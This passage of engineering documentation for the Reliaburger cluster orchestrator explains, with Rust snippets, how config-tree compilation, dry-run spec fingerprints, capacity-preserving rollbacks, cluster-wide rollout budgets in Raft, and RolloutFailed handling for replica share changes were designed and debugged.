Put `web` in both `prod/web.toml` and `staging/web.toml`, then compile the tree. The namespaces differ, but `Config` stores apps under their bare names. Inserting the second `web` used to replace the first without even a warning. The same problem affected jobs and builds.

Until one serialised manifest can represent repeated names across namespaces, the compiler refuses this tree and names both namespaces in its error. Apply the manifests separately or give the resources distinct names. Treating an unrepresentable identity as an error keeps the output honest: a successful compile cannot quietly omit a namespace's workload. Same-namespace duplicate definitions keep the existing deterministic last-file-wins policy and its warning.

The merge returns `Result<Vec<String>, RelishError>`: warnings are the successful value, while an identity collision is an error. The `?` operator on each recursive merge returns that error all the way to the CLI, so it cannot print a partial manifest. Regressions cover apps, jobs and builds with explicit namespaces, plus two directory-derived app namespaces.

## A compile either includes the whole tree or fails

A malformed workload next to a valid one used to produce a warning and a successful partial manifest. The CLI printed that manifest and exited zero, so a build pipeline could deploy it as if every file had been processed. Malformed defaults and unreadable subdirectories had similar escape paths.

Parsing and reading errors now return through `Result` and `?`, including errors from recursive directories. Defaults must load successfully before the compiler considers workloads, and a broken TOML symlink is an error with its path. Duplicate-definition warnings remain separate from missing input. Regression fixtures mix good and bad files, repeat the case in a nested namespace directory, break a defaults file and supply an unreadable symlink. Each must fail before the CLI can emit a partial manifest.

## Defaults must survive compilation

A shared `memory` limit is useful only if it reaches the resolved app. The old directory compiler accepted any TOML keys in `_defaults.toml`, but copied only `image`. Typed defaults now carry image, memory, CPU and environment into apps and jobs, plus deployment settings into apps. Unknown keys and malformed values fail with the defaults file's path. A default image does not turn an explicit host executable or script into a container.

Inheritance merges fields: a child directory can change CPU while keeping its parent's image and memory. Environment keys and deployment options merge individually. A workload's explicit fields win, including `max_unavailable = 0` and `auto_rollback = false`; omitted options inherit. An empty environment table adds no overrides. Regression fixtures resolve parent, child and workload values, then round-trip the manifest to prove its resource settings survive serialization.

### One configuration tree for CLI and GitOps

A repository containing `_defaults.toml` used to compile through the CLI and fail through GitOps: Lettuce tried to parse the defaults file as a workload. A directory namespace also disappeared on the Git path. We now pass both inputs to `compile_sources`, an internal resolver that accepts a `BTreeMap<PathBuf, String>`. `BTreeMap` visits keys in order, so the resolver can process the root files and then each child directory deterministically. The filesystem adapter reads the tree; the Git adapter reads the verified commit under the configured watch directory.

Both paths inherit typed defaults and use the nearest directory name when a workload omits its namespace. The watch root itself contributes no namespace. The resolver returns `Result<CompileResult, TreeError>`: `?` propagates a malformed file or identity collision before a caller can use partial desired state. GitOps refuses duplicate definitions, while CLI compilation retains its warning for deterministic overrides within one namespace. Neither can represent two resources of the same kind and bare name in different namespaces.

The regression compares physical CLI compilation with a real Git sync under a watched subdirectory, first unsigned and then with a trusted SSH commit signature. It checks the resulting app specification and resource identity. Other cases cover nested defaults, directory-only namespaces, duplicate definitions and malformed trees. These exercise the adapters and the sync diff as well as the resolver.
### Comparing a complete deployment specification

A dry run used to compare only image strings. Keeping an image unchanged while
changing replicas, a port, environment variables or resource limits therefore
printed an unchanged workload. The preview now fingerprints the complete
serialized desired specification. Namespace is part of the resource identity:
`app.team/web` and `app.other/web` have separate evidence. Replica ordinals are
placement details, so they do not alter an app's desired-spec fingerprint.

The API returns this evidence for apps, jobs, namespace quotas and permissions.
Council state supplies the authoritative app, namespace and permission specs;
local job checkpoints supply job specs. The endpoint filters the result through
the caller's app and namespace scope. If different executions of one logical
job have different specifications, their combined evidence is unknown.

An absent fingerprint cannot prove equality. The plan prints `?` and serializes
`unknown` for incomplete evidence, while a known image change still proves an
update. An offline preview states that its creates assume no live comparison.
A failed live lookup returns an error instead of manufacturing an empty cluster.
Tests exercise the client-to-router-to-agent path and same-image changes, along
with quotas, permissions, namespace separation and incomplete evidence.

## A rollback must not cost capacity

Here's a three-replica app on one node, with the default `max_surge = 1` and `auto_rollback = true`. The rollout starts `web-g1-0` on the new version; it goes healthy; an old instance retires to make room. Then `web-g1-1` fails its health check. What should the node do?

What it did was tear down every replacement, healthy ones included, and stop. Only the case with nothing retired produced `RolledBack`; anything else was recorded as `Halted`. So the app ended on two replicas, the two old ones that hadn't retired yet. Now picture an app with a managed volume. It always rolls stop-first, because two processes must never write the same directory, so the only old instance retires *before* its replacement starts. A bad image then fails the replacement, the abort kills it, and the app runs nothing at all. That's auto-rollback turning a bad deploy into an outage.

The fix starts from the right invariant: an abort never ends below `min(healthy new + remaining old, replicas)`. When nothing has retired, killing the replacements is fine, and that's still what happens. When something has, `restore_previous_capacity` rolls *backwards*. It starts previous-spec instances for the ordinals no remaining old instance holds, and only retires a healthy replacement once one of them is healthy. It reuses `plan_rolling_step`, the same pure planner the forward rollout uses, with the healthy replacements in the "old" seat:

```rust
let step = crate::meat::deploy_types::plan_rolling_step(
    ordinals.len() as u32,          // the replicas the restoration must cover
    restored.healthy.len() as u32,  // previous-spec instances up and healthy
    0,
    to_retire.len() as u32,         // healthy replacements still serving
    rollout.config.max_surge,
    rollout.config.max_unavailable,
);
```

So the budget the operator set holds in both directions, and the volume app rolls back stop-first like it rolled forward. If the previous spec won't start either, the healthy replacements stay and the result is `Halted`, with the reason.

The node needs the previous spec to do that, and it didn't keep it: `StoreDeployedSpec` overwrote it. The op now answers the spec it replaced (`HashMap::insert` already returns the old value, as an `Option`), and a rolled-back node stores it back, so its reports and the next rollout see what really runs.

The abort's inputs grew to nine, so they travel as one struct:

```rust
#[derive(Debug, Clone, Copy)]
pub(super) struct AbortedRollout<'a> {
    pub(super) app_name: &'a str,
    pub(super) spec: &'a AppSpec,
    pub(super) previous: Option<&'a AppSpec>,
    pub(super) started: &'a Replacements,
    pub(super) remaining_old: &'a [InstanceId],
    // ...
}
```

`<'a>` is a *lifetime parameter*. Every field borrows from the caller's stack frame, and `'a` names how long those borrows last, so the compiler can check that no `AbortedRollout` outlives the vectors it points into. In C you'd pass the pointers and hope; in Go the garbage collector would keep them alive. And because every field is a reference or a number, the struct can derive `Copy`: passing it around copies a handful of pointers, never the data behind them.

## One node at a time

The second problem was bigger. Every node's placement reconciler polls the leader for its assignments, and when an app's spec changed every node got the new one on the same poll and rolled its share at once. `max_surge` and `max_unavailable` bounded each node's share, not the app. An app with one replica per node was therefore fully down on every redeploy, and a version that started fine but served garbage reached every node before anyone noticed.

We looked at three answers (decision D10 in #674). Full leader-coordinated rollouts, with the rollout's progress in Raft and one surge budget across the cluster, are what the whitepaper always described, and they're a lot of machinery. Documenting the per-node behaviour is honest and fixes nothing. The middle road is what shipped: the leader releases a spec change to one node at a time and waits for that node's share to be healthy before the next.

The interesting part is where the progress lives: nowhere new. Each node's reconciler already records the spec it last finished deploying (the `Applied` fingerprint in its checkpoint). It now tells the agent, the agent puts it in its state report, and the leader reads it from there. A new leader gets the same reports, so it carries on where the old one stopped, without a line of rollout state in Raft. The decision itself is a pure function in `src/cluster/rollout.rs`:

```rust
pub enum Release<'a> {
    Desired,
    Hold(&'a AppSpec),
}

pub fn plan_release<'a>(
    desired: &AppSpec,
    rollouts: Option<&'a AppRollouts>,
    shares: &BTreeMap<NodeId, NodeShare>,
) -> BTreeMap<NodeId, Release<'a>>
```

`Hold` borrows the last fully rolled-out spec straight out of the council's record, and the `'a` on the return type says so: the plan can't outlive the `AppRollouts` it borrowed from. The `BTreeMap` isn't an accident either. It iterates in key order, so "nodes in node-id order" falls out of the type rather than a sort someone might forget.

Versions are compared by `rollout_fingerprint`, a SHA-256 of the spec with `replicas` and `ordinals` set aside. The leader holds the whole app and each node runs its share under its own count and ordinals, so those two fields always differ between the two views of the same version. Setting them aside also means a scale change is never mistaken for a rollout.

A held node keeps whatever it runs. It starts the held spec only for a first placement, and follows a scale change only of the version it already runs. That matters after a failover: a new leader whose reports haven't arrived yet sees every node as unsettled and may hold a node that already finished. Holding means "don't touch", so the worst a stale view costs is time.

## One budget for the whole cluster

One node at a time is safe and slow. A daemon app on forty nodes rolls forty times in a row, however much spare room the cluster has, and `max_surge = 5` makes no difference, because each node spends the table on its own share. Worse, the next release needs more than "one at a time". 0.4.1's drain takes a node's apps down so the node can reboot, and a drain and a deploy of the same app at the same moment must not add up to an outage. They need one budget to spend, and something that keeps the books. That's [#1776](https://github.com/reliaburger/reliaburger/issues/1776), and it's what D10 set aside as "a lot of machinery". It turned out to be less than feared, because the machinery from the last section stays: nodes still roll their own shares, and the leader still reads their progress from their reports. What moves into Raft is the ledger.

`AppRollouts` grows an `active: Option<ClusterRollout>`: the version the rollout goes to, its budget, and its steps. A `NodeStep` says "this node may roll its share to this version, spending this much surge and this much unavailability". The budget is the app's `[deploy]` table read as one number for the whole cluster: with `max_surge = 1`, one extra instance across every node, not one per node. Each tick the leader asks a pure function what should change:

```rust
pub fn plan_advance(
    app_id: &AppId,
    desired: &AppSpec,
    rollouts: Option<&AppRollouts>,
    nodes: &BTreeMap<NodeId, NodeProgress>,
    now_unix_ms: u64,
) -> Option<RolloutAdvance>
```

The answer is a `RolloutAdvance`: maybe a new rollout, the nodes whose steps finished (their share reports healthy on the step's version), the new steps, and whether the whole thing is done. New steps go to nodes in node-id order while the budget lasts. The leader commits the advance in one `RolloutsAdvanced` Raft entry before any node is handed the spec, and `plan_release` now hands the new version only to a node that runs it already, runs nothing of the app yet, or holds a step. That ordering is the whole point. If the leader dies a millisecond after granting node 3 a step, the new leader reads that step from the council and counts it against the budget. Before, a new leader rebuilt everything from reports, which was enough for "one at a time" (the first unconverged node is the same node whoever asks), but not for a budget: a report sent before node 3 picked up its step shows node 3 idle, and a leader that believed it would spend the budget twice.

The `Option` return is how "nothing to do" looks in Rust: steady state returns `None` and the leader writes nothing. The function never sees a clock or a socket; `now_unix_ms` comes in as an argument, so every rule is a unit test, and the Raft entry carries the same time to every replica. A state machine must be deterministic, and `SystemTime::now()` inside `apply` would give each replica a different answer (that bit us once already, with the CRL's `updated_at`).

Unavailability is the subtle half. A node that has lost two replicas to a crash is already two below target, whatever the rollout does, so the planner counts, for each node, the larger of its step's `unavailable` and what's already down there, and refuses a step that would raise the total past `max_unavailable`. A step on a node that's already down by at least as much as the step spends costs nothing extra, so it may go ahead even when failures have spent the budget, but only alone. The first draft let every such step go at once. Then a cluster test rolled all three nodes of a one-replica-per-node app together, and every replica was down at the same moment. The likeliest cause was the test harness, not the cluster: two tests shared a stand-in listener on port 8080, each test runs in its own process, and when the process holding the listener ended, every node's health check failed at once. Each node was then already "down", each step cost nothing, and the planner granted them all. The new tests got ports of their own, but a check that fails everywhere at once can happen outside a test too, so the rule changed as well. Alone, a broken replica still doesn't wedge the rollout that fixes it, and a flapping check can't take the whole app with it. Surge is simpler: failures don't add to it. A blue-green node stands its whole share up at once, which can be more than the whole budget; such a step may run, but only alone.

Two rules turn the ledger into a rollout you can reason about.

**Superseding.** A newer spec of the same app ends the rollout in flight: it goes into `history` as `Superseded` (or `Failed`, if its version had been marked), and a new rollout starts for the new spec. A node's deploy can't be stopped halfway, so the steps still in flight move to the new rollout, re-targeted at the newest spec: the node finishes what it's doing and rolls on inside the same step, which spends the larger of the two versions' costs. The first version kept the old version on a carried step and ended it after 30 seconds on whatever the node reported, and the review found two holes in that. A node whose deploy halted (`auto_rollback = false`) never reports a settled share, so its step never ended, it was never handed the fix, and the fix (or the rollback) reached no node at all. And the 30 seconds were measured between the old leader's clock and the new one's. Now a step ends only when its node runs the step's version healthy or leaves the placement, and the planner reads no clock at all. The council made a matching mistake: it checked every step in flight against the *new* budget, so lowering `max_surge` across a supersede was refused, every tick, for as long as the carried steps ran. It now checks only the steps an advance grants.

The proptest missed all of this, because it only ever rolled out one version. Its replacement models a cluster: nodes that deploy what they're handed and take down what that deploy really takes down, halt or roll back, lose replicas, go quiet, leave and join; and an operator who supersedes, rolls back and changes the budget between versions. It found both bugs on the old code before either fix.

**Rollback is a rollout.** Applying the spec that last rolled out everywhere, while another is in flight, used to be ungated: it *was* the last released spec, so every node got it at once. Now a rollout in flight gates it like any other, its kind says `Rollback`, and it spends the same budget.

The council guards its own invariants too. Each app's record has a `generation`, and an advance names the generation it was planned from, so one planned by a deposed leader (or planned twice) is refused, not applied on top. An advance whose steps would spend more surge than the budget is refused whole. And an advance for an app whose spec moved on is refused: the next tick plans a new rollout for the new spec.

The proptest is the one #1776 asked for, in the form the review led to. `rollouts_stay_in_budget_and_finish_through_supersedes` runs a model cluster of up to six nodes through forty rounds. Each round the operator may apply a new version with a different budget, roll back, or move a node out of the placement or back in; the leader records a release, plans an advance and has the council apply it; and every node acts on what it's handed: starts it, finishes it, fails and halts or rolls back, loses replicas or goes quiet. A deploy takes down what its own `[deploy]` table lets it, so a node mid-deploy really is down by that much. After every round the test checks that the council applied the leader's advance, that every node deploying anything but a first placement does it inside a step in flight that pays for what the deploy spends, and that the steps in flight stay within the budget, save what a superseded rollout carried over and one step alone. Then the failures stop, the operator applies one more version, and every node must end on it with the rollout closed. A planner that's safe because it never grants anything would pass the checks and fail the ending.

A second review found the window the old 30-second grace had covered (#3081). A rollback re-targets a carried step at the version the node ran before, and the leader may still hold that node's report from *before* it picked up its old step: "v1, healthy". Ended on that report, the step frees its budget while the node deploys v2 with no step at all. The fix compares no two machines' clocks. The leader keeps, in memory only, a note per carried step: the node's report when it first saw the step, and whether two newer ones have arrived since. Receive deadlines are monotonic instants on that leader, so the order is all it needs, and the second newer report was certainly sent after the leader saw the step. A carried step ends only after two. A new leader starts with an empty note, which costs two reports' wait and nothing else. (That the two were always a report interval apart turned out to matter too; see [the rule that was counting ticks](#the-rule-that-was-counting-ticks).) The model's nodes now report late, and on the code before the fix the proptest found the escape at once. The review of the fix found the count resting on an assumption the node didn't meet: a node mid-deploy reported nothing converged for the app. It did, in fact, until the deploy ended: the reconciler marked the app pending in its own checkpoint but told the agent only afterwards, so for minutes its reports went on saying "converged on v1, healthy", and the two newer reports the guard waited for said it too. One line closes it, a `publish_converged` right after the pending mark, with a reconciler test that reads what the node reports while a deploy runs. The model's nodes now report their old version until they publish, behind a switch the test sets to what the reconciler does; flipped, the proptest finds the escape again. It found a cousin too: a node whose report still shows nothing of the app, while it has in fact just started its first replica, was handed the new spec outright and rolled with no step. Such a node is now handed the current spec *held*, as a first placement only (`Release::FirstPlacement`), so a node that already runs something waits for its step.

**The drain spends it too.** The ledger was built with a second spender in mind, and 0.4.1's drain is it ([#3098](https://github.com/reliaburger/reliaburger/issues/3098)). A drain moves replicas, not versions, so its steps are a second kind, `ReplicaStep`, kept beside the rollout in `AppRollouts::relocating` and committed in the same advance. `plan_advance` counts what they spend as replicas down before it looks at any node, and it grants no step to a node the drain is emptying: that node's replicas reach the new version by starting it on another node, as first placements. The two share the ledger, not the ceiling: the rollout checks it against the table the node rolls with, the drain against the app's own. Chapter 20, "Moving Day", walks through the drain's side.

The record is also the history #1776 asked for. `relish history` prints the council's rollouts under the per-node table: the last ten that ended, then the one in flight with every step (which node, to which version, what it spent, and when it was granted and finished). An ended rollout keeps only a summary, `RolloutSummary`: its version, kind, budget, times, outcome and how many steps on how many nodes (#3077). The council's record is cloned several times a tick and goes into every snapshot, and ten ended rollouts of a daemon app on a thousand nodes, each with its steps, would make one app's record hundreds of kilobytes.

And every change turns into `deploy` events on the leader, so `relish events` shows a rollout step by step. The first version recorded them from the leader's own writes: the events of an advance whose write had been answered. A write that timed out but committed later lost its events (#3076). Now the leader reads them from the committed record instead. `RolloutObserver` keeps the last record it saw for each app, and `rollout_events(before, after)`, another pure function, names what changed between the two: a rollout that started (and the one it superseded), the steps granted and finished, told apart by node and grant time, and a rollout that completed. However late an advance commits, the next record the leader reads shows it. A new leader's first read is only its baseline, so what changed before it led has no events from it. And when two advances commit between two reads, which happens after a late commit, the diff sees only where they ended up: a step granted and finished in between keeps its finish but not its grant, and the steps a superseded rollout finished in between are gone with its summary. Events are a view of the record, not the record; `relish history` is the record.

## Stop retrying a bad version

With `auto_rollback` on, a failed node rolled back locally, the reconciler saw a failed deploy, and retried the same spec with backoff, up to every five minutes, forever. Each retry made a new generation, a new failing container and a new history entry. Meanwhile the client had been told "deploy started".

Decision D11 picked `RolloutFailed` over reverting the desired spec. Reverting sounds tidier, but with GitOps on it fights: Lettuce would apply the bad spec again on its next sync. So the node reports the abort (the agent now sends a `RolloutAborted` event after the error that caused it, and the reconciler posts it to the leader's `/v1/rollouts/failed`), and the leader commits `RolloutFailed` with the fingerprint, the node and the reason. Over mTLS the leader checks that the report's node is the one named in the caller's certificate, so a node can only report its own failures. From then on the planner hands that fingerprint to nobody who isn't already running it. The state machine clears the mark when a *different* spec arrives and keeps it for the same one, so a GitOps re-sync doesn't restart the failure loop. `relish status` prints it, `relish wtf` raises a warning that says how to clear it, and the desired-apps API carries it.

The first version of that rule had a hole, and the end-to-end run for #870 fell into it (#929). The state machine decided "different" by comparing fingerprints, and a fingerprint sets `replicas` aside. That's right for the planner, which must not mistake a scale change for a new version. It's wrong for the mark. An operator who saw `RolloutFailed`, changed `replicas` and applied again got a commit, new instances, and the same old `RolloutFailed`. Nothing they could do short of changing the image moved it on. Now `apply_app_spec` compares the whole spec with the one it replaces:

```rust
let identical = self.state.apps.get(app_id) == Some(spec);
self.state.apps.insert(app_id.clone(), spec.clone());
if !identical && let Some(rollouts) = self.state.rollouts.get_mut(app_id) {
    rollouts.failed = None;
}
```

`AppSpec` derives `PartialEq`, so `==` compares every field, the way Go's `reflect.DeepEqual` would but checked at compile time: a type without `PartialEq` wouldn't compile here. `get` returns an `Option<&AppSpec>` and `spec` is already a `&AppSpec`, so `Some(spec)` builds the same type and the comparison needs no cloning. The `if !identical && let Some(..) = ..` is the let chain from Chapter 1, here mixing a plain boolean with a pattern. Any change now clears the mark, and with it gone the planner releases the spec node by node again. A scale change of a version that's still broken fails on the first node and is marked again, which is what "retry" should mean. An identical apply still keeps the mark, as D11-B decided, but it no longer passes in silence: after the commit, the leader's apply stream checks whether the app's current spec is still `RolloutFailed`, and if it is, `relish apply` prints a warning naming the node and the reason and saying the same spec isn't retried.

The leader also commits `RolloutReleased` once every node an app is placed on runs its current spec healthy. That gives the council the last ten distinct specs that rolled out everywhere, which is both what held nodes fall back on and where `relish rollback` now looks first, so a rollback still works after every node has restarted.

The two records then met in the 0.2.1 jobs soak (#1110). An upgrade walk restarts each node, and each restart gives up that node's replicas, so the leader moves them around. The version doesn't change, but a node's share does, and a node redeployed its share when that changed (the next section fixes that). Mid-walk, the VMs were full, node 1's redeploy of frontend failed and rolled back, and node 1 reported the failure. The state machine checked only that the report named the current spec, which it did, and marked the version `RolloutFailed`. That version had already rolled out on every node. The leader had no previous spec to hold the app on, because it *was* the previous spec, and the mark stayed until someone applied a different one. `relish wtf` warned about it for as long as the soak ran, while every replica kept serving.

So the state machine now refuses a failure report whose fingerprint matches the newest released spec. A node that can't redeploy a healthy version has hit a capacity or runtime problem, not a bad version: it logs the refusal, backs off and tries again, and the replica checks report any shortfall. A failure of a *new* version after a release is still marked, since the released spec is the old one.

### Moving a replica isn't a rollout

That refusal stopped the false mark. It didn't stop node 1 from tearing down a healthy frontend to start an identical one, which is where the trouble began (#1111).

Why did it redeploy at all? The placement reconciler hands a node its share of an app as the app's spec with `replicas` set to the share and `ordinals` naming the replicas (Chapter 2 tells how ordinals got there). The fingerprint the reconciler compares includes the ordinals, so a move is a new assignment. Then the agent asks whether it can take the change in place, and the only change it used to accept was a bigger count with every old ordinal kept, the #346 scale-up. Anything else, two ordinals swapped, one leaving while another arrives, went to `rolling_redeploy`, which starts `frontend-g1-0` beside `frontend-0` for every replica on the node. Same image, same everything, a new generation. On a node with room that's only churn. On a full node it can't even start, because a rolling replacement surges: it needs room for the new replica before the old one goes. Starting the one arriving ordinal would have fitted, since the departing one was about to free exactly that much.

So the agent now looks at what actually changed:

```rust
fn share_change(previous: &AppSpec, wanted: &AppSpec) -> Option<ShareChange> {
    let (Replicas::Fixed(_), Replicas::Fixed(_)) = (previous.replicas, wanted.replicas) else {
        return None;
    };
    let mut same_version = previous.clone();
    same_version.replicas = wanted.replicas;
    same_version.ordinals.clone_from(&wanted.ordinals);
    if same_version != *wanted {
        return None;
    }
    let before: BTreeSet<u32> = previous.replica_ordinals().into_iter().collect();
    let after: BTreeSet<u32> = wanted.replica_ordinals().into_iter().collect();
    Some(ShareChange {
        arriving: after.difference(&before).copied().collect(),
        departing: before.difference(&after).copied().collect(),
    })
}
```

The first half asks "is this the same version?" by copying the old spec, overwriting the two share fields with the new ones, and comparing the result with the whole new spec. If anything else differs, an image, an environment variable, a health check, it's a new version and it rolls. The second half is set arithmetic. `BTreeSet` is the standard library's ordered set, and `difference` returns an iterator over the elements of one set that aren't in the other, like Python's `after - before`. The iterator yields `&u32` references into the set, and `copied()` turns them into plain `u32` values so `collect()` can build an owned `Vec`. Using an ordered set also means `[2, 0]` and `[0, 2]` are the same share, whichever order the leader listed them in.

`share_change_in_place` then checks the node itself: one running instance per ordinal of the previous share, and none of them waiting on a restart. A node halfway through a failed rollout, or with a crash-looping replica, still rolls, because "start what's missing" only makes sense when what's there is healthy. If it all checks out, the agent retires the departing replicas through the same drain-and-stop path a rollout uses, and only then starts the arriving ones. Retiring first is deliberate. The leader has already given the departing ordinal to another node, so this node isn't its home any more, and stopping it first hands a full node back the room the new replica needs. The replicas that stay in the share are never touched.

What if it stops partway, say a replica left and then the arriving one was refused for capacity? The node no longer runs its previous share, so recording that would be a lie, and the retry would see too few instances and roll. It records the previous share minus the replicas that already left, and the retry starts only what's missing. A version change still takes the old road: `a_moved_share_with_a_new_version_still_rolls` moves a share and changes the image in the same deploy, and every replica comes back as a new generation.

The soak taught us one more thing. When a rollout did abort, the node told the leader `rolled back — old instances preserved`, which says what happened to the instances but not why. The real cause, "node capacity cannot admit cpu=100m mem=32Mi", was in the error event just before the abort, and the reconciler dropped it. Now `deploy_outcome` puts the first error in front of the abort's own reason, so the `RolloutFailed` mark and `relish wtf` say why a rollout failed as well as what it left behind.

That fix had a blind spot, which the Wyse lab found in 0.3.5 (#2609). nginx ran six replicas at one CPU each, and `relish scale nginx --replicas 12` placed nine. That part was right: three replicas had no node with a free CPU. But `relish apps --unhealthy` said `RolloutFailed on wyse-1: node capacity cannot admit cpu=1000m …; rolled back — old instances preserved`. Nothing had rolled back. The nine placed replicas, three of them new, kept serving. What had happened was smaller. wyse-1's share changed, its replicas couldn't take the change in place, so it rolled the version they already ran, and the first replacement didn't fit. The node aborted and told the leader, and the leader marked the version. The released-spec refusal above didn't catch it, because a version that runs nine of twelve replicas has never finished rolling out everywhere.

The node knows better than the leader here. Its reconciler remembers what it had converged on before the deploy, and if that's the same version (the same `rollout_fingerprint`, at whatever share) and the node simply had no room, the roll was no rollout. So `deploy_outcome` now keeps the error that stopped a roll beside the abort, as a `cause: Option<Box<DeployWaitError>>`. The `Box` is there because the enum contains itself. An enum value is as big as its largest variant, so a variant holding a `DeployWaitError` directly would need infinite size, and the compiler refuses it. A `Box` is a pointer to a heap allocation, so the variant stores one pointer, much like a `*DeployWaitError` field in Go. Then `rollout_of_a_new_version` turns such an abort back into its capacity refusal:

```rust
match outcome {
    Err(DeployWaitError::RolloutAborted {
        cause: Some(cause), ..
    }) if matches!(*cause, DeployWaitError::CapacityRefused { .. })
        && converged_on_version(converged_before, version) =>
    {
        Err(*cause)
    }
    other => other,
}
```

The pattern only matches an abort whose `cause` is `Some`, and binds the box inside it to `cause`. The `if` after the pattern is a match guard: the arm matches only when the pattern fits and the condition holds, and everything else falls through to `other` untouched. `*cause` looks inside the box in the guard, and in the arm's body it moves the error back out. The outcome is now the node's capacity refusal, so the reconciler retries at the capacity pace, the leader hears about the replica that didn't fit and moves it, and nobody marks a version that never failed. When no node has room, the app reports what the scheduler knows, `unschedulable: placed 9 of 12 replicas: …`.

The first version of this fix matched every abort of the converged version, whatever its cause, and a review caught why that's wrong. A converged version can start crash-looping. Its replicas then aren't all running, so the node can't take a share change in place and rolls instead, and the roll's replacement fails its health check. That *is* news: a version that no longer passes its own health check. Swallowing it would leave the leader handing the broken version to every empty node. So only a capacity refusal is let off, and a failed health check, or an abort that names no cause at all, is still reported.

The same review found a second gap. Only a rollback put the node's entry back to "converged". An abort can also halt: with `auto_rollback = false`, or when the old capacity can't be brought back, the healthy replacements stay beside the old instances. The entry then stayed `Pending`, and two things went wrong. A held assignment (one the rollout hasn't reached yet) deploys only from a converged entry, so it never tried again. Any other one did try again, but now `converged_before` said `Pending`, so its abort looked like a new version's and was reported: #2609 all over again.

The first answer restored the old entry after a halt too, and a second review caught what that hid. The version is right: the deploy was of the version the node had converged on, so the old instances and every replacement the halt kept run it. The share may not be. If one replacement came up before the next was refused, the node runs the old replicas plus that one. When the leader then gives the node its old share back, the assignment matches the restored entry exactly, and the reconciler, which skips anything it has already converged on, never deploys again to retire the leftover. And the reconciler can't see from a halt what the node kept.

So the entry after a halt now names the version and sets the share aside. `version_without_share` keeps the spec but clears its `ordinals`. Every assignment names its ordinals, so none ever matches that entry, and the next one always deploys. Everything that asks only "which version does this node run?" still gets the right answer: `held_assignment_applies` lets a held assignment through, and the convergence report tells the leader the version. A rollback still restores the old entry exactly, since then the node runs exactly its old share.

That left one case where the node's own record was wrong. A halt that started nothing and retired nothing leaves exactly the old instances, but Bun went on recording the new spec as the one it runs, because only a rollback put the previous spec back. That was a bug of its own, not just #2609's. Halt a new version with `auto_rollback = false` because the node is full, then apply it again once there's room. The node found the new spec "already running" with a capacity refusal pending, took the empty in-place change, and completed, while every instance still ran the old version. `abort_rollout` now records the previous spec for that halt too, and `a_halt_that_started_nothing_keeps_the_previous_spec_recorded` checks both halves.

A review of that fix found its other half (#2610). A halt that kept a healthy replacement leaves a node running two versions. Say its share is ordinals 0 and 1 on v1, and a roll to v2 replaces ordinal 0, retires the old 0, and then can't fit ordinal 1. With `auto_rollback = false` it halts: ordinal 0 runs v2, ordinal 1 runs v1, and Bun records v2, because that's the spec it was asked to run and the one the new replica's restarts need. Retry v2 once there's room, and `share_change_in_place` sees two running replicas at ordinals {0, 1}, the recorded share, with a capacity refusal pending. It took the empty in-place change and sent `Complete`, so the reconciler recorded v2 as converged while ordinal 1 still ran v1.

There were two ways to fix it. Bun could record the previous spec after such a halt, as it now does for a halt that changed nothing. But that's just as wrong the other way round: ordinal 0 runs v2, and when the leader sends v1 back, the same empty change would leave it there. The question `share_change_in_place` really has to answer is whether every replica it keeps was launched from the recorded spec. A `WorkloadInstance` doesn't carry the `AppSpec` it was launched from, only its image and OCI spec, so Bun now keeps the answer where the knowledge is. When a rollout stops partway with its new spec recorded (a halt, a failed cleanup, a retirement or finalisation that went wrong), the worker sends `NoteOutdatedInstances` naming the replacements that run the new spec, and the agent loop adds every other instance of the app to `outdated_instances`, a `HashSet<InstanceId>`. `share_change_in_place` splits the instances into the ones the change retires and the ones it keeps, using `Iterator::partition`, which sorts one iterator into two collections by a predicate in a single pass. If any kept instance is outdated, it answers `None` and the deploy rolls.

Retiring an outdated replica is fine, though. If the leader moves the refused ordinal 1 away, the node's share becomes {0}: the change retires ordinal 1 and keeps the v2 replica, so it still happens in place, with no roll on a node that was just shown to be full. The worker skips the note when the stopped roll was of the same version at another share, the #2609 case, since its old replicas run that version too. A review of the fix found three loose ends. The marks lived only in memory, so a restarted Bun forgot them, and a grown share after a restart kept the v1 replica in place again. A restarted Bun rebuilds them from its adoption records instead. Each record holds the app spec the instance was launched from: a fresh launch writes the recorded spec of that moment, and a rolling replacement writes the spec it rolled out. After adoption, `mark_outdated_adoptions` marks every adopted instance whose record names another version than the app's recorded spec (compared with `rollout_fingerprint`, which sets the share aside), or another image. The marks are now kept per app as well, and dropped when a rollout or a fresh deploy completes and when the app is stopped or retired, so a fresh deploy that reuses `default__web-1` doesn't inherit an old mark. And two early exits stored the new spec over old instances without marking anything: a stopped app whose routing couldn't be restored, and a rollout whose generation counter was spent. Both now record the previous spec again, as a halt that started nothing does.

The same review found the leader's side of a restart after such a halt. `retain_live_assignments` rechecks every converged entry against the running instances when the reconciler starts, and turned any count mismatch into `Pending`. A halt that kept an extra replica is exactly such a mismatch, and a held assignment never deploys over `Pending`, so the leftover replica was never retired. An `Applied` entry means the last deploy here finished on that version, so a node that still runs some of its replicas still runs that version. Now the entry keeps it without a share, through `version_without_share`, and only a node running nothing of the app goes back to `Pending`.

That last clause hid the same trap one step further on, and the 0.3.5 jobs soak walked into it (#2700). A blue-green app pinned to node 3 had a rollout fail there for room, and rolled back: both old replicas kept serving, and the leader held the app on its previous spec. Then the soak powered node 3 off for 22 seconds. Bun came back with no instances of the app, so `retain_live_assignments` set its entry to `Pending`, and the leader, reading a report with nothing of the app in it, handed the node the held spec. A held assignment deploys only from no entry or a converged one, so the reconciler skipped it every cycle. The app ran nowhere for 51 minutes, until the soak's next step happened to be `relish rollback`, which cleared the failed mark and with it the hold. A failed rollout is meant to stop the cluster retrying the new spec, not to stop a node running the old one.

The leader was already right: a node whose report shows nothing of the app is handed the previous spec, never the failed one. The node had to tell "a deploy that halted part-way" from "a share I lost". Both leave `Pending`; only the first leaves instances behind. So for a held assignment with a pending entry, the reconciler now asks the agent for its instances, and if none of the app is starting, running or unhealthy, it treats the share as a first placement again:

```rust
let lost = matches!(applied.get(&key), Some(AssignmentState::Pending))
    && runs_no_instance_of(&cmd_tx, &key, io_timeout).await;
if !held_assignment_applies(applied.get(&key), &spec, lost) {
    continue; // the rollout hasn't reached this node yet
}
```

`&&` short-circuits as in C, so the agent is asked only for a held app whose entry is pending, which is rare, and never in steady state. An agent that doesn't answer in time counts as "it may run something", so the node leaves the share alone rather than deploy over instances it can't see. `active_instances`, the count `retain_live_assignments` already made, moved into a function of its own so both questions use the same list of live states.

